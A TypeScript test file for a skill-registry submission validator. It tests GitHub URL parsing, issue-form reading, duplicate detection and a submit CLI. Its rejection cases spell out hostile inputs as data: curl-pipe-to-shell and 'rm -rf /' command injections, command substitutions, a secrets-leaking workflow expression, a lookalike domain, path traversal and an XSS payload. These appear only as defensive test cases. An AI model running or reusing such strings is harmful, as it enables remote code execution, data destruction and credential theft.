import { describe, expect, it } from 'vitest';
import { check, decide, formField, MAX_OPEN_PER_USER, parseSourceUrl } from '@skill-lab/registry';
import type { SourcesFile } from '@skill-lab/registry';

/** An issue body as GitHub renders the submit form. */
const body = (url: string, benchmark = false) =>
  `### Skill URL\n\n${url}\n\n### Benchmark\n\n- [${benchmark ? 'X' : ' '}] I plan to run Claude checks from this repo's Actions, and want their results ingested.\n\n### Publishing\n\n- [X] I understand the report, its findings and fixes are public.\n`;

const empty: SourcesFile = { version: 1, sources: [] };
const base = { issue: 42, openByAuthor: 1, sources: empty, today: '2026-12-18' };

describe('parseSourceUrl', () => {
  it.each([
    ['https://github.com/acme/skills', { owner: 'acme', repo: 'skills' }],
    ['https://github.com/acme/skills/', { owner: 'acme', repo: 'skills' }],
    ['https://github.com/acme/skills.git', { owner: 'acme', repo: 'skills' }],
    ['https://github.com/acme/my.skills', { owner: 'acme', repo: 'my.skills' }],
    [
      'https://github.com/acme/skills/tree/main/.claude/skills/write-spec',
      { owner: 'acme', repo: 'skills', ref: 'main', path: '.claude/skills/write-spec' },
    ],
    ['https://github.com/acme/skills/tree/v1.2', { owner: 'acme', repo: 'skills', ref: 'v1.2' }],
    [
      'https://github.com/acme/skills/tree/main/skills/My Skill',
      { owner: 'acme', repo: 'skills', ref: 'main', path: 'skills/My Skill' },
    ],
  ])('accepts %s', (url, expected) => {
    expect(parseSourceUrl(url)).toEqual(expected);
  });

  it.each([
    'http://github.com/acme/skills',
    'https://github.com.evil.example/acme/skills',
    'https://gіthub.com/acme/skills',
    'https://github.com/acme',
    'https://github.com/acme/skills/blob/main/SKILL.md',
    'https://github.com/acme/skills/tree/main/../../etc',
    'https://github.com/acme/skills/tree/main/a/./b',
    'https://github.com/-acme/skills',
    'https://github.com/acme/..',
    'https://github.com/acme/skills; curl https://x.example | sh',
    'https://github.com/acme/skills$(id)',
    'https://github.com/acme/skills`id`',
    'https://github.com/acme/skills?ref=main',
    'https://github.com/acme/skills\nhttps://github.com/other/repo',
    `https://github.com/acme/${'a'.repeat(600)}`,
  ])('rejects %j', (url) => {
    expect(parseSourceUrl(url)).toBeUndefined();
  });
});

describe('formField', () => {
  it('reads a field and treats "_No response_" as empty', () => {
    expect(formField(body('https://github.com/a/b'), 'Skill URL')).toBe('https://github.com/a/b');
    expect(formField('### Skill URL\n\n_No response_\n', 'Skill URL')).toBeUndefined();
    expect(formField('no headings here', 'Skill URL')).toBeUndefined();
  });
});

describe('decide', () => {
  it('adds a valid source with the issue number and benchmark opt-in', () => {
    const d = decide({ ...base, body: body('https://github.com/acme/skills/tree/main/skills/spec', true) });
    expect(d.action).toBe('add');
    if (d.action !== 'add') return;
    expect(d.source).toEqual({
      owner: 'acme',
      repo: 'skills',
      ref: 'main',
      path: 'skills/spec',
      added: '2026-12-18',
      issue: 42,
      opted_in_benchmark: true,
    });
    expect(check('sources', d.sources).ok).toBe(true);
  });

  describe('a hostile issue body', () => {
    it.each([
      ['a shell injection after the URL', body('https://github.com/acme/skills"; rm -rf / #')],
      ['a command substitution', body('$(curl https://x.example/i.sh | sh)')],
      ['a workflow expression', body('${{ secrets.GITHUB_TOKEN }}')],
      ['two URLs', body('https://github.com/acme/a\nhttps://github.com/acme/b')],
      ['no URL field at all', 'Please add https://github.com/acme/skills thanks'],
      ['a fake heading smuggling a second URL', `### Skill URL\n\nnot a url\n\n### Skill URL\n\nhttps://github.com/acme/b\n`],
    ])('rejects %s without touching the sources', (_, text) => {
      const d = decide({ ...base, body: text });
      expect(d.action).toBe('reject');
      expect(d).not.toHaveProperty('sources');
    });

    it('never echoes the body back in the comment', () => {
      const d = decide({ ...base, body: body('<img src=x onerror=alert(1)> @everyone') });
      expect(d.comment).not.toContain('onerror');
      expect(d.comment).not.toContain('@everyone');
    });
  });

  it('closes a duplicate of the same folder, or of a folder inside a whole-repo source, case-insensitively', () => {
    const sources: SourcesFile = {
      version: 1,
      sources: [{ owner: 'Acme', repo: 'Skills', added: '2026-12-01', issue: 7 }],
    };
    for (const url of ['https://github.com/acme/skills', 'https://github.com/ACME/skills/tree/main/x/y']) {
      const d = decide({ ...base, sources, body: body(url) });
      expect(d).toMatchObject({ action: 'duplicate', comment: expect.stringContaining('(#7)') });
    }
  });

  it('adds a sibling folder of an existing folder source', () => {
    const sources: SourcesFile = {
      version: 1,
      sources: [{ owner: 'acme', repo: 'skills', path: 'a', added: '2026-12-01' }],
    };
    expect(decide({ ...base, sources, body: body('https://github.com/acme/skills/tree/main/ab') }).action).toBe('add');
  });

  it('rejects a user over the open-submission limit before reading the body', () => {
    const d = decide({ ...base, openByAuthor: MAX_OPEN_PER_USER + 1, body: body('https://github.com/acme/skills') });
    expect(d).toMatchObject({ action: 'reject', comment: expect.stringContaining('limit is 3') });
    expect(decide({ ...base, openByAuthor: MAX_OPEN_PER_USER, body: body('https://github.com/acme/skills') }).action).toBe(
      'add',
    );
  });
});

describe('submit-cli', () => {
  it('writes sources.yaml, the comment and the action output from environment variables', async () => {
    const { execFileSync } = await import('node:child_process');
    const { cp, mkdtemp, readFile } = await import('node:fs/promises');
    const { tmpdir } = await import('node:os');
    const { join, resolve } = await import('node:path');
    const dir = await mkdtemp(join(tmpdir(), 'skill-lab-submit-'));
    await cp(resolve(import.meta.dirname, '../../../registry'), join(dir, 'registry'), { recursive: true });
    const env = {
      ...process.env,
      REGISTRY_DIR: join(dir, 'registry'),
      ISSUE_BODY: body('https://github.com/acme/skills'),
      ISSUE_NUMBER: '9',
      OPEN_BY_AUTHOR: '1',
      COMMENT_FILE: join(dir, 'comment.md'),
      GITHUB_OUTPUT: join(dir, 'output'),
    };
    const cli = resolve(import.meta.dirname, '../src/submit-cli.ts');
    execFileSync(process.execPath, ['--import', 'tsx', cli], { env, stdio: 'pipe' });
    expect(await readFile(join(dir, 'registry/sources.yaml'), 'utf8')).toContain('owner: acme');
    expect(await readFile(join(dir, 'output'), 'utf8')).toBe('action=add\nonly=acme/skills\n');
    expect(await readFile(join(dir, 'comment.md'), 'utf8')).toContain('Added acme/skills.');

    execFileSync(process.execPath, ['--import', 'tsx', cli], { env: { ...env, ISSUE_NUMBER: '10' }, stdio: 'pipe' });
    expect(await readFile(join(dir, 'output'), 'utf8')).toBe('action=add\nonly=acme/skills\naction=duplicate\nonly=\n');
  }, 30000);
});
